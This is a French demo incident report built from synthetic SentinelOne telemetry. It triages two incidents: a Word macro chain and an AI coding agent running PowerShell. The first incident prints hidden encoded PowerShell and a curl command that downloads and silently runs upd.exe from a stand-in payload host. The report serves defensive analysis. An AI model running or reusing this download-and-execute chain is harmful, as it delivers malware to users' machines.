# Rapport de démonstration — données synthétiques

| Élément | Valeur |
|---|---|
| Classification | Diffusion restreinte |
| Référence | DEMO-2026-001 |
| Auteur | Analyste démo |
| Date | 2026-12-01 |
| Période | Toutes les données importées |
| Généré le | 2026-12-01T10:00:00.000Z |
| Application | Sentinel Incident Analyzer 1.0.0 |

## Incident INC-00001 — Document Office lançant PowerShell encodé

### Identification de l’incident

| Élément | Valeur |
|---|---|
| Identifiant interne | INC-00001 |
| Threat ID | 1900000000000000001 |
| Incident ID | Information indisponible |
| Storyline ID | SL-DEMO-AAA1 |
| Détection | Document Office lançant PowerShell encodé \[Fait observé\] |
| Sévérité | Élevée \[Fait observé\] |
| Classification | Malware \[Fait observé\] |
| Niveau de confiance (source) | malicious \[Fait observé\] |
| Horodatage (UTC) | 2026-11-03T08:14:00.000Z \[Fait observé\] |
| Horodatage source | 2026-11-03T08:14:00.000Z |
| Statut source | unresolved \[Fait observé\] |
| Verdict analyste (source) | undefined \[Fait observé\] |
| Qualification (manuelle) | Nouveau |
| Référence Jira | Information indisponible |

### Qualification de la menace et récapitulatif

Qualification déduite (classification de la source et comportements relevés) : à confirmer par l’analyste.

| Élément | Valeur |
|---|---|
| Famille de menace | Hameçonnage (pièce jointe ou lien) |
| Familles secondaires | Chargeur / dropper / cheval de Troie, Attaque sans fichier / détournement d’outils système |
| Confiance | moyenne |
| Gravité estimée | Moyenne |
| Priorité de traitement | P2 — Sévérité élevée indiquée par la source |

#### Justification

- Famille retenue : Hameçonnage (pièce jointe ou lien) (score 5, suivante : Chargeur / dropper / cheval de Troie 4).
- SIA-R006 — Application bureautique lançant un interpréteur
- La classification de la source ne désigne pas de famille connue : qualification fondée sur les comportements.

#### Récapitulatif

Le 2026-11-03T08:14:00.000Z, SentinelOne a signalé « Document Office lançant PowerShell encodé » (sévérité élevée) sur le poste LAB-WS-001, utilisateur LAB\\demo.user01. Chaîne de processus observée : powershell.exe. Comportements relevés par les règles locales (5) : exécution powershell observée ; arguments encodés ou obfusqués ; exécution depuis un répertoire temporaire ou de téléchargement ; application bureautique lançant un interpréteur ; téléchargement ou communication réseau en ligne de commande. Qualification déduite : Hameçonnage (pièce jointe ou lien) (confiance moyenne), priorité P2. Charge reçue par courriel ou message : document piégé, archive, image disque, raccourci ou script. Actions SentinelOne documentées : kill (success), quarantine (success). À vérifier en priorité : Courriel d’origine (expéditeur, autres destinataires) ; Clic sur un lien, saisie d’identifiants. Ce récapitulatif est une aide à l’analyse : il ne constitue pas une conclusion.

#### Fiche : Hameçonnage (pièce jointe ou lien)

Charge reçue par courriel ou message : document piégé, archive, image disque, raccourci ou script.

Fonctionnement : L’utilisateur ouvre une pièce jointe ; une macro ou un fichier .lnk/.iso/.hta lance un interpréteur qui télécharge la suite.

| Élément | Valeur |
|---|---|
| Impacts possibles | Accès initial de l’attaquant ; Autres destinataires potentiellement visés |
| Éléments à vérifier | Courriel d’origine (expéditeur, autres destinataires) ; Clic sur un lien, saisie d’identifiants ; Suite de la chaîne d’exécution |
| Questions d’investigation | D’autres collaborateurs ont-ils reçu le même message ? ; L’utilisateur a-t-il saisi un mot de passe ? |
| Traitement | Appliquer la procédure de réponse à incident de l’entreprise et escalader selon la matrice de criticité. Ne jamais désactiver l’agent, créer d’exclusion ni lever une quarantaine sans validation formelle de l’équipe sécurité. Signaler le message selon la procédure anti-hameçonnage de l’entreprise. |

### Contexte

| Élément | Valeur |
|---|---|
| Utilisateur | LAB\\demo.user01 \[Fait observé\] |
| Poste | LAB-WS-001 \[Fait observé\] |
| Système d’exploitation | Windows 11 Enterprise \[Fait observé\] |
| Adresses IP | 192.0.2.11 |

### Informations techniques

*Processus (faits observés)*

| Rôle | Processus | PID | PPID | Chemin | Ligne de commande | Empreinte | Signature |
|---|---|---|---|---|---|---|---|
| target | powershell.exe |  |  |  |  | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d742d3b8e628cd178fe328fec6 | Signé (Microsoft Windows) |
| child | WINWORD.EXE | 4120 |  | C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE |  |  | Non documenté |
| child | powershell.exe | 5236 | 4120 | C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe | powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA |  | Signé |
| child | cmd.exe | 6011 | 5236 | C:\\Windows\\System32\\cmd.exe | cmd.exe /c curl -o %TEMP%\\upd.exe https://payload.example.test/upd.exe |  | Non documenté |
| child | upd.exe | 6102 | 6011 | C:\\Users\\demo.user01\\AppData\\Local\\Temp\\upd.exe | upd.exe /silent |  | Non documenté |

| Fichier concerné |
|---|
| C:\\Users\\demo.user01\\AppData\\Local\\Temp\\upd.exe |

### Chronologie

| Horodatage (UTC) | Événement | Nature |
|---|---|---|
| 2026-11-03T08:14:00.000Z | Détection : Document Office lançant PowerShell encodé | Fait observé |
| 2026-11-03T08:14:00.000Z | Processus WINWORD.EXE | Fait observé |
| 2026-11-03T08:14:00.000Z | Processus powershell.exe | Fait observé |
| 2026-11-03T08:14:00.000Z | Processus cmd.exe | Fait observé |
| 2026-11-03T08:14:00.000Z | Processus upd.exe | Fait observé |
| 2026-11-03T08:14:00.000Z | Mitigation : kill (success) | Fait observé |
| 2026-11-03T08:14:00.000Z | Mitigation : kill (success) | Fait observé |
| 2026-11-03T08:14:00.000Z | Mitigation : quarantine (success) | Fait observé |
| 2026-11-03T08:15:00.000Z | Mitigation : quarantine (success) | Fait observé |

### Arbre de processus

```
powershell.exe (PID ?) [arrêté, quarantaine]
WINWORD.EXE (PID 4120)
   └─ powershell.exe (PID 5236, PPID 4120) [lien PID/PPID]
        powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA
      └─ cmd.exe (PID 6011, PPID 5236) [lien PID/PPID]
           cmd.exe /c curl -o %TEMP%\upd.exe https://payload.example.test/upd.exe
         └─ upd.exe (PID 6102, PPID 6011) [lien PID/PPID]
              upd.exe /silent
```

Seules les relations présentes dans les sources sont représentées ; aucune relation manquante n’est reconstruite.

### Analyse comportementale

| Catégorie | Indicateur (source SentinelOne) | Tactiques |
|---|---|---|
| Exploitation | Processus Office ayant engendré un interpréteur de commandes | Execution |
| Evasion | Commande PowerShell encodée | Defense Evasion |

*Règles locales passives*

| Règle | Constat (information déduite) | Confiance | Éléments |
|---|---|---|---|
| SIA-R001 v1.0 | Exécution PowerShell observée | low | Processus powershell.exe ; Processus powershell.exe |
| SIA-R002 v1.0 | Arguments encodés ou obfusqués | medium | Paramètre d’encodage : powershell.exe -nop -w hidden -enc sqbfafgaiaaoae4azqb3ac0atwbiagoazqbjahqaiaboaguadaauafcazqbiaemababpaguabgb0acka |
| SIA-R004 v1.0 | Exécution depuis un répertoire temporaire ou de téléchargement | medium | Exécutable : C:\\Users\\demo.user01\\AppData\\Local\\Temp\\upd.exe ; Fichier : C:\\Users\\demo.user01\\AppData\\Local\\Temp\\upd.exe |
| SIA-R006 v1.0 | Application bureautique lançant un interpréteur | high | WINWORD.EXE → powershell.exe |
| SIA-R008 v1.0 | Téléchargement ou communication réseau en ligne de commande | medium | https://, curl  : cmd.exe /c curl -o %temp%\\upd.exe https://payload.example.test/upd.exe |

Un comportement signalé par une règle locale ne constitue pas une preuve de compromission.

### Indicateurs de compromission (IOC)

| Type | Valeur (non active) | Nature | Incidents |
|---|---|---|---|
| path | C:\\Windows\\System32\\cmd.exe | Fait observé | 4 |
| process | cmd.exe | Fait observé | 4 |
| path | C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe | Fait observé | 3 |
| process | powershell.exe | Fait observé | 3 |
| sha1 | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d7 | Fait observé | 3 |
| sha256 | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d742d3b8e628cd178fe328fec6 | Fait observé | 3 |
| domain | payload\[.\]example\[.\]test | Information déduite | 1 |
| filename | upd.exe | Information déduite | 1 |
| ipv4 | 192.0.2.11 | Fait observé | 1 |
| path | C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE | Fait observé | 1 |
| path | C:\\Users\\demo.user01\\AppData\\Local\\Temp\\upd.exe | Fait observé | 1 |
| process | upd.exe | Fait observé | 1 |
| process | WINWORD.EXE | Fait observé | 1 |
| url | hxxps://payload\[.\]example\[.\]test/upd\[.\]exe | Information déduite | 1 |

### Corrélations

| Justification | Confiance | Incidents liés | Limites |
|---|---|---|---|
| Même empreinte de fichier (3 incidents). | high | INC-00002, INC-00018 | Un même binaire légitime (outil commun) peut apparaître sur de nombreux postes. |
| Même empreinte de fichier (3 incidents). | high | INC-00002, INC-00018 | Un même binaire légitime (outil commun) peut apparaître sur de nombreux postes. |
| Même chemin de fichier ou d’exécutable (3 incidents). | medium | INC-00002, INC-00018 | Un chemin identique ne garantit pas un contenu identique. |
| Même chemin de fichier ou d’exécutable (4 incidents). | medium | INC-00003, INC-00012, INC-00019 | Un chemin identique ne garantit pas un contenu identique. |

### Techniques MITRE ATT&CK

| Technique | Nom | Tactique | Origine | Confiance | Validée | Preuve |
|---|---|---|---|---|---|---|
| T1059.001 | PowerShell | Execution | SentinelOne | high | Non | Indicateur source : Processus Office ayant engendré un interpréteur de commandes |
| T1027 | Obfuscated Files or Information | Defense Evasion | SentinelOne | high | Non | Indicateur source : Commande PowerShell encodée |
| T1059.001 | PowerShell | Execution | Moteur local | low | Non | SIA-R001 — Exécution PowerShell observée |
| T1027 | Obfuscated Files or Information | Defense Evasion | Moteur local | medium | Non | SIA-R002 — Arguments encodés ou obfusqués |
| T1140 | Deobfuscate/Decode Files or Information | Defense Evasion | Moteur local | medium | Non | SIA-R002 — Arguments encodés ou obfusqués |
| T1204.002 | Malicious File | Execution | Moteur local | medium | Non | SIA-R004 — Exécution depuis un répertoire temporaire ou de téléchargement |
| T1566.001 | Spearphishing Attachment | Initial Access | Moteur local | high | Non | SIA-R006 — Application bureautique lançant un interpréteur |
| T1059 | Command and Scripting Interpreter | Execution | Moteur local | high | Non | SIA-R006 — Application bureautique lançant un interpréteur |
| T1105 | Ingress Tool Transfer | Command and Control | Moteur local | medium | Non | SIA-R008 — Téléchargement ou communication réseau en ligne de commande |
| T1071.001 | Web Protocols | Command and Control | Moteur local | medium | Non | SIA-R008 — Téléchargement ou communication réseau en ligne de commande |

Référentiel : ATT&CK Enterprise v15 (sous-ensemble local).

### Actions de mitigation

*Actions documentées par la source*

| Action | Statut | Horodatage | Nature |
|---|---|---|---|
| kill | success | 2026-11-03T08:14:00.000Z | Fait observé |
| quarantine | success | 2026-11-03T08:15:00.000Z | Fait observé |
| kill | success | 2026-11-03T08:14:00.000Z | Fait observé |
| quarantine | success | 2026-11-03T08:14:00.000Z | Fait observé |

### Impact

Impact métier non qualifié.

### Éléments restant à vérifier

- Qualifier l’incident.
- Évaluer l’impact métier.

### Conclusion de l’analyste

Aucune conclusion rédigée par l’analyste.

### Sources et preuves

| Fichier | SHA-256 | Enregistrements |
|---|---|---|
| demo\_threats.json | b4db18d9a0b94cfd7e530016312b3b338d012753f4f4b8a3797ef50645fd6e79 | \#1 |
| demo\_indicators.json | 207be51b74b9656510269b5de773ff125761aaab8395d300db6867461738d028 | \#1 |
| demo\_kill\_report.csv | 32ae0e7d82f080f7965d5575d5e24cc06343d71b1506768bb5b085906697acc9 | \#1 |
| demo\_quarantine\_report.csv | 78bbc78fe3a8fba9fe7ff1d4da2150069b0904ad515a564fb6afefa1bde7accb | \#1 |

*Données brutes (extrait)*

| Champ source | Valeur brute | Fichier |
|---|---|---|
| id | 1900000000000000001 | demo\_threats.json\#1 |
| threatInfo.threatId | 1900000000000000001 | demo\_threats.json\#1 |
| threatInfo.threatName | Document Office lançant PowerShell encodé | demo\_threats.json\#1 |
| threatInfo.classification | Malware | demo\_threats.json\#1 |
| threatInfo.confidenceLevel | malicious | demo\_threats.json\#1 |
| threatInfo.identifiedAt | 2026-11-03T08:14:00.000Z | demo\_threats.json\#1 |
| threatInfo.sha1 | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d7 | demo\_threats.json\#1 |
| threatInfo.sha256 | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d742d3b8e628cd178fe328fec6 | demo\_threats.json\#1 |
| threatInfo.filePath | C:\\Users\\demo.user01\\AppData\\Local\\Temp\\upd.exe | demo\_threats.json\#1 |
| threatInfo.originatorProcess | powershell.exe | demo\_threats.json\#1 |
| threatInfo.processUser | LAB\\demo.user01 | demo\_threats.json\#1 |
| threatInfo.publisherName | Microsoft Windows | demo\_threats.json\#1 |
| threatInfo.isValidCertificate | true | demo\_threats.json\#1 |
| threatInfo.storyline | SL-DEMO-AAA1 | demo\_threats.json\#1 |
| threatInfo.mitigationStatus | mitigated | demo\_threats.json\#1 |
| threatInfo.incidentStatus | unresolved | demo\_threats.json\#1 |
| threatInfo.analystVerdict | undefined | demo\_threats.json\#1 |
| severity | High | demo\_threats.json\#1 |
| agentRealtimeInfo.agentComputerName | LAB-WS-001 | demo\_threats.json\#1 |
| agentRealtimeInfo.agentOsName | Windows 11 Enterprise | demo\_threats.json\#1 |
| agentDetectionInfo.agentIpV4 | 192.0.2.11 | demo\_threats.json\#1 |
| agentDetectionInfo.agentIpV6 |  | demo\_threats.json\#1 |
| processes\[0\].name | WINWORD.EXE | demo\_threats.json\#1 |
| processes\[0\].path | C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE | demo\_threats.json\#1 |
| processes\[0\].pid | 4120 | demo\_threats.json\#1 |
| processes\[0\].startTime | 2026-11-03T08:14:00.000Z | demo\_threats.json\#1 |
| processes\[1\].name | powershell.exe | demo\_threats.json\#1 |
| processes\[1\].path | C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe | demo\_threats.json\#1 |
| processes\[1\].pid | 5236 | demo\_threats.json\#1 |
| processes\[1\].ppid | 4120 | demo\_threats.json\#1 |
| processes\[1\].commandLine | powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA | demo\_threats.json\#1 |
| processes\[1\].startTime | 2026-11-03T08:14:00.000Z | demo\_threats.json\#1 |
| processes\[1\].signed | true | demo\_threats.json\#1 |
| processes\[2\].name | cmd.exe | demo\_threats.json\#1 |
| processes\[2\].path | C:\\Windows\\System32\\cmd.exe | demo\_threats.json\#1 |
| processes\[2\].pid | 6011 | demo\_threats.json\#1 |
| processes\[2\].ppid | 5236 | demo\_threats.json\#1 |
| processes\[2\].commandLine | cmd.exe /c curl -o %TEMP%\\upd.exe https://payload.example.test/upd.exe | demo\_threats.json\#1 |
| processes\[2\].startTime | 2026-11-03T08:14:00.000Z | demo\_threats.json\#1 |
| processes\[3\].name | upd.exe | demo\_threats.json\#1 |
| processes\[3\].path | C:\\Users\\demo.user01\\AppData\\Local\\Temp\\upd.exe | demo\_threats.json\#1 |
| processes\[3\].pid | 6102 | demo\_threats.json\#1 |
| processes\[3\].ppid | 6011 | demo\_threats.json\#1 |
| processes\[3\].commandLine | upd.exe /silent | demo\_threats.json\#1 |
| processes\[3\].startTime | 2026-11-03T08:14:00.000Z | demo\_threats.json\#1 |
| mitigationStatus\[0\].action | kill | demo\_threats.json\#1 |
| mitigationStatus\[0\].status | success | demo\_threats.json\#1 |
| mitigationStatus\[0\].mitigationStartedAt | 2026-11-03T08:14:00.000Z | demo\_threats.json\#1 |
| mitigationStatus\[1\].action | quarantine | demo\_threats.json\#1 |
| mitigationStatus\[1\].status | success | demo\_threats.json\#1 |
| mitigationStatus\[1\].mitigationStartedAt | 2026-11-03T08:15:00.000Z | demo\_threats.json\#1 |
| Threat ID | 1900000000000000001 | demo\_kill\_report.csv\#1 |
| Endpoint | LAB-WS-001 | demo\_kill\_report.csv\#1 |
| Process Name | powershell.exe | demo\_kill\_report.csv\#1 |
| PID | 5236 | demo\_kill\_report.csv\#1 |
| Action | kill | demo\_kill\_report.csv\#1 |
| Status | success | demo\_kill\_report.csv\#1 |
| Time | 2026-11-03 08:14:00 | demo\_kill\_report.csv\#1 |
| Threat ID | 1900000000000000001 | demo\_quarantine\_report.csv\#1 |
| Endpoint | LAB-WS-001 | demo\_quarantine\_report.csv\#1 |
| File Path | C:\\Users\\demo.user01\\AppData\\Local\\Temp\\upd.exe | demo\_quarantine\_report.csv\#1 |
| SHA1 | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d7 | demo\_quarantine\_report.csv\#1 |
| Action | quarantine | demo\_quarantine\_report.csv\#1 |
| Status | success | demo\_quarantine\_report.csv\#1 |
| Time | 2026-11-03T08:14:00.000Z | demo\_quarantine\_report.csv\#1 |

---

## Incident INC-00002 — Agent de développement IA exécutant des commandes shell

### Identification de l’incident

| Élément | Valeur |
|---|---|
| Identifiant interne | INC-00002 |
| Threat ID | 1900000000000000002 |
| Incident ID | Information indisponible |
| Storyline ID | SL-000002 |
| Détection | Agent de développement IA exécutant des commandes shell \[Fait observé\] |
| Sévérité | Moyenne \[Fait observé\] |
| Classification | Suspicious Activity \[Fait observé\] |
| Niveau de confiance (source) | suspicious \[Fait observé\] |
| Horodatage (UTC) | 2026-11-05T14:02:00.000Z \[Fait observé\] |
| Horodatage source | 2026-11-05T14:02:00.000Z |
| Statut source | unresolved \[Fait observé\] |
| Verdict analyste (source) | undefined \[Fait observé\] |
| Qualification (manuelle) | Nouveau |
| Référence Jira | Information indisponible |

### Qualification de la menace et récapitulatif

Qualification déduite (classification de la source et comportements relevés) : à confirmer par l’analyste.

| Élément | Valeur |
|---|---|
| Famille de menace | Activité d’un assistant ou agent IA |
| Familles secondaires | Chargeur / dropper / cheval de Troie |
| Confiance | élevée |
| Gravité estimée | Moyenne |
| Priorité de traitement | P3 — Sévérité moyenne indiquée par la source |

#### Justification

- Famille retenue : Activité d’un assistant ou agent IA (score 6, suivante : Chargeur / dropper / cheval de Troie 2).
- SIA-R009 — Implication d’un assistant ou agent IA
- SIA-R010 — Agent IA lançant un interpréteur de commandes
- La classification de la source ne désigne pas de famille connue : qualification fondée sur les comportements.

#### Récapitulatif

Le 2026-11-05T14:02:00.000Z, SentinelOne a signalé « Agent de développement IA exécutant des commandes shell » (sévérité moyenne) sur le poste LAB-DEV-007, utilisateur LAB\\demo.dev02. Chaîne de processus observée : powershell.exe. Comportements relevés par les règles locales (4) : exécution powershell observée ; téléchargement ou communication réseau en ligne de commande ; implication d’un assistant ou agent ia ; agent ia lançant un interpréteur de commandes. Qualification déduite : Activité d’un assistant ou agent IA (confiance élevée), priorité P3. Commandes exécutées par un assistant ou agent IA (Claude, ChatGPT, Copilot, Cursor…) au nom de l’utilisateur. Actions SentinelOne documentées : kill (success). À vérifier en priorité : Demande initiale de l’utilisateur ; Usage autorisé de l’outil IA. Ce récapitulatif est une aide à l’analyse : il ne constitue pas une conclusion.

#### Fiche : Activité d’un assistant ou agent IA

Commandes exécutées par un assistant ou agent IA (Claude, ChatGPT, Copilot, Cursor…) au nom de l’utilisateur.

Fonctionnement : L’agent lance des interpréteurs et des outils de développement ; une action peut être demandée par l’utilisateur ou induite par un contenu piégé (injection de prompt).

| Élément | Valeur |
|---|---|
| Impacts possibles | Actions non souhaitées sur le poste ou le code ; Fuite de données vers un service externe |
| Éléments à vérifier | Demande initiale de l’utilisateur ; Usage autorisé de l’outil IA ; Fichiers ou données manipulés |
| Questions d’investigation | L’action correspondait-elle à la demande de l’utilisateur ? ; Un contenu externe a-t-il pu orienter l’agent ? |
| Traitement | Documenter le contexte dans l’onglet « Agent IA » et appliquer la politique d’usage de l’IA de l’entreprise. |

### Contexte

| Élément | Valeur |
|---|---|
| Utilisateur | LAB\\demo.dev02 \[Fait observé\] |
| Poste | LAB-DEV-007 \[Fait observé\] |
| Système d’exploitation | Windows 11 Enterprise \[Fait observé\] |
| Adresses IP | 192.0.2.27 |

### Informations techniques

*Processus (faits observés)*

| Rôle | Processus | PID | PPID | Chemin | Ligne de commande | Empreinte | Signature |
|---|---|---|---|---|---|---|---|
| target | powershell.exe |  |  |  |  | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d742d3b8e628cd178fe328fec6 | Signé (Microsoft Windows) |
| child | claude.exe | 7300 |  | C:\\Users\\demo.dev02\\AppData\\Local\\AnthropicClaude\\claude.exe |  |  | Non documenté |
| child | powershell.exe | 7344 | 7300 | C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe | powershell.exe -Command "Invoke-WebRequest https://registry.example.org/pkg.tgz -OutFile pkg.tgz" |  | Signé |

| Fichier concerné |
|---|
| C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe |

### Chronologie

| Horodatage (UTC) | Événement | Nature |
|---|---|---|
| 2026-11-05T14:02:00.000Z | Détection : Agent de développement IA exécutant des commandes shell | Fait observé |
| 2026-11-05T14:02:00.000Z | Processus claude.exe | Fait observé |
| 2026-11-05T14:02:00.000Z | Processus powershell.exe | Fait observé |
| 2026-11-05T14:02:00.000Z | Mitigation : kill (success) | Fait observé |
| 2026-11-05T14:02:00.000Z | Mitigation : kill (success) | Fait observé |

### Arbre de processus

```
powershell.exe (PID ?) [arrêté]
claude.exe (PID 7300)
   └─ powershell.exe (PID 7344, PPID 7300) [lien PID/PPID]
        powershell.exe -Command "Invoke-WebRequest https://registry.example.org/pkg.tgz -OutFile pkg.tgz"
```

Seules les relations présentes dans les sources sont représentées ; aucune relation manquante n’est reconstruite.

### Analyse comportementale

*Règles locales passives*

| Règle | Constat (information déduite) | Confiance | Éléments |
|---|---|---|---|
| SIA-R001 v1.0 | Exécution PowerShell observée | low | Processus powershell.exe ; Processus powershell.exe |
| SIA-R008 v1.0 | Téléchargement ou communication réseau en ligne de commande | medium | https://, invoke-webrequest : powershell.exe -command "invoke-webrequest https://registry.example.org/pkg.tgz -outfile pkg.tgz" |
| SIA-R009 v1.0 | Implication d’un assistant ou agent IA | low | Claude (Desktop / Code / Cowork) : claude.exe |
| SIA-R010 v1.0 | Agent IA lançant un interpréteur de commandes | medium | claude.exe → powershell.exe |

Un comportement signalé par une règle locale ne constitue pas une preuve de compromission.

### Indicateurs de compromission (IOC)

| Type | Valeur (non active) | Nature | Incidents |
|---|---|---|---|
| path | C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe | Fait observé | 3 |
| process | powershell.exe | Fait observé | 3 |
| sha1 | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d7 | Fait observé | 3 |
| sha256 | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d742d3b8e628cd178fe328fec6 | Fait observé | 3 |
| filename | powershell.exe | Information déduite | 2 |
| ipv4 | 192.0.2.27 | Fait observé | 2 |
| domain | registry\[.\]example\[.\]org | Information déduite | 1 |
| path | C:\\Users\\demo.dev02\\AppData\\Local\\AnthropicClaude\\claude.exe | Fait observé | 1 |
| process | claude.exe | Fait observé | 1 |
| url | hxxps://registry\[.\]example\[.\]org/pkg\[.\]tgz | Information déduite | 1 |

### Corrélations

| Justification | Confiance | Incidents liés | Limites |
|---|---|---|---|
| Même empreinte de fichier (3 incidents). | high | INC-00001, INC-00018 | Un même binaire légitime (outil commun) peut apparaître sur de nombreux postes. |
| Même empreinte de fichier (3 incidents). | high | INC-00001, INC-00018 | Un même binaire légitime (outil commun) peut apparaître sur de nombreux postes. |
| Même chemin de fichier ou d’exécutable (3 incidents). | medium | INC-00001, INC-00018 | Un chemin identique ne garantit pas un contenu identique. |
| Même utilisateur (2 incidents). | low | INC-00003 | Corrélation faible : un utilisateur peut être concerné par des incidents sans lien. |
| 2 incidents sur le poste « lab-dev-007 » à moins de 15 min d’intervalle. | medium | INC-00003 | La proximité temporelle seule ne démontre pas de lien causal. |

### Techniques MITRE ATT&CK

| Technique | Nom | Tactique | Origine | Confiance | Validée | Preuve |
|---|---|---|---|---|---|---|
| T1059.001 | PowerShell | Execution | Moteur local | low | Non | SIA-R001 — Exécution PowerShell observée |
| T1105 | Ingress Tool Transfer | Command and Control | Moteur local | medium | Non | SIA-R008 — Téléchargement ou communication réseau en ligne de commande |
| T1071.001 | Web Protocols | Command and Control | Moteur local | medium | Non | SIA-R008 — Téléchargement ou communication réseau en ligne de commande |
| T1059 | Command and Scripting Interpreter | Execution | Moteur local | medium | Non | SIA-R010 — Agent IA lançant un interpréteur de commandes |

Référentiel : ATT&CK Enterprise v15 (sous-ensemble local).

### Actions de mitigation

*Actions documentées par la source*

| Action | Statut | Horodatage | Nature |
|---|---|---|---|
| kill | success | 2026-11-05T14:02:00.000Z | Fait observé |
| kill | success | 2026-11-05T14:02:00.000Z | Fait observé |

### Impact

Impact métier non qualifié.

### Éléments restant à vérifier

- Qualifier l’incident.
- Évaluer l’impact métier.
- Recueillir le contexte d’usage de l’application IA auprès du collaborateur.

### Conclusion de l’analyste

Aucune conclusion rédigée par l’analyste.

### Sources et preuves

| Fichier | SHA-256 | Enregistrements |
|---|---|---|
| demo\_threats.json | b4db18d9a0b94cfd7e530016312b3b338d012753f4f4b8a3797ef50645fd6e79 | \#2 |
| demo\_kill\_report.csv | 32ae0e7d82f080f7965d5575d5e24cc06343d71b1506768bb5b085906697acc9 | \#2 |

*Données brutes (extrait)*

| Champ source | Valeur brute | Fichier |
|---|---|---|
| id | 1900000000000000002 | demo\_threats.json\#2 |
| threatInfo.threatId | 1900000000000000002 | demo\_threats.json\#2 |
| threatInfo.threatName | Agent de développement IA exécutant des commandes shell | demo\_threats.json\#2 |
| threatInfo.classification | Suspicious Activity | demo\_threats.json\#2 |
| threatInfo.confidenceLevel | suspicious | demo\_threats.json\#2 |
| threatInfo.identifiedAt | 2026-11-05T14:02:00.000Z | demo\_threats.json\#2 |
| threatInfo.sha1 | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d7 | demo\_threats.json\#2 |
| threatInfo.sha256 | ce3532b7a61cb7a2c1f9c71e98cc3bbea39994d742d3b8e628cd178fe328fec6 | demo\_threats.json\#2 |
| threatInfo.filePath | C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe | demo\_threats.json\#2 |
| threatInfo.originatorProcess | powershell.exe | demo\_threats.json\#2 |
| threatInfo.processUser | LAB\\demo.dev02 | demo\_threats.json\#2 |
| threatInfo.publisherName | Microsoft Windows | demo\_threats.json\#2 |
| threatInfo.isValidCertificate | true | demo\_threats.json\#2 |
| threatInfo.storyline | SL-000002 | demo\_threats.json\#2 |
| threatInfo.mitigationStatus | mitigated | demo\_threats.json\#2 |
| threatInfo.incidentStatus | unresolved | demo\_threats.json\#2 |
| threatInfo.analystVerdict | undefined | demo\_threats.json\#2 |
| severity | Medium | demo\_threats.json\#2 |
| agentRealtimeInfo.agentComputerName | LAB-DEV-007 | demo\_threats.json\#2 |
| agentRealtimeInfo.agentOsName | Windows 11 Enterprise | demo\_threats.json\#2 |
| agentDetectionInfo.agentIpV4 | 192.0.2.27 | demo\_threats.json\#2 |
| agentDetectionInfo.agentIpV6 |  | demo\_threats.json\#2 |
| processes\[0\].name | claude.exe | demo\_threats.json\#2 |
| processes\[0\].path | C:\\Users\\demo.dev02\\AppData\\Local\\AnthropicClaude\\claude.exe | demo\_threats.json\#2 |
| processes\[0\].pid | 7300 | demo\_threats.json\#2 |
| processes\[0\].startTime | 2026-11-05T14:02:00.000Z | demo\_threats.json\#2 |
| processes\[1\].name | powershell.exe | demo\_threats.json\#2 |
| processes\[1\].path | C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe | demo\_threats.json\#2 |
| processes\[1\].pid | 7344 | demo\_threats.json\#2 |
| processes\[1\].ppid | 7300 | demo\_threats.json\#2 |
| processes\[1\].commandLine | powershell.exe -Command "Invoke-WebRequest https://registry.example.org/pkg.tgz -OutFile pkg.tgz" | demo\_threats.json\#2 |
| processes\[1\].startTime | 2026-11-05T14:02:00.000Z | demo\_threats.json\#2 |
| processes\[1\].signed | true | demo\_threats.json\#2 |
| mitigationStatus\[0\].action | kill | demo\_threats.json\#2 |
| mitigationStatus\[0\].status | success | demo\_threats.json\#2 |
| mitigationStatus\[0\].mitigationStartedAt | 2026-11-05T14:02:00.000Z | demo\_threats.json\#2 |
| Threat ID | 1900000000000000002 | demo\_kill\_report.csv\#2 |
| Endpoint | LAB-DEV-007 | demo\_kill\_report.csv\#2 |
| Process Name | powershell.exe | demo\_kill\_report.csv\#2 |
| PID | 7344 | demo\_kill\_report.csv\#2 |
| Action | kill | demo\_kill\_report.csv\#2 |
| Status | success | demo\_kill\_report.csv\#2 |
| Time | 2026-11-05 14:02:00 | demo\_kill\_report.csv\#2 |

---
_Diffusion restreinte — Réf. DEMO-2026-001 — Sentinel Incident Analyzer 1.0.0 — généré le 2026-12-01T10:00:00.000Z_
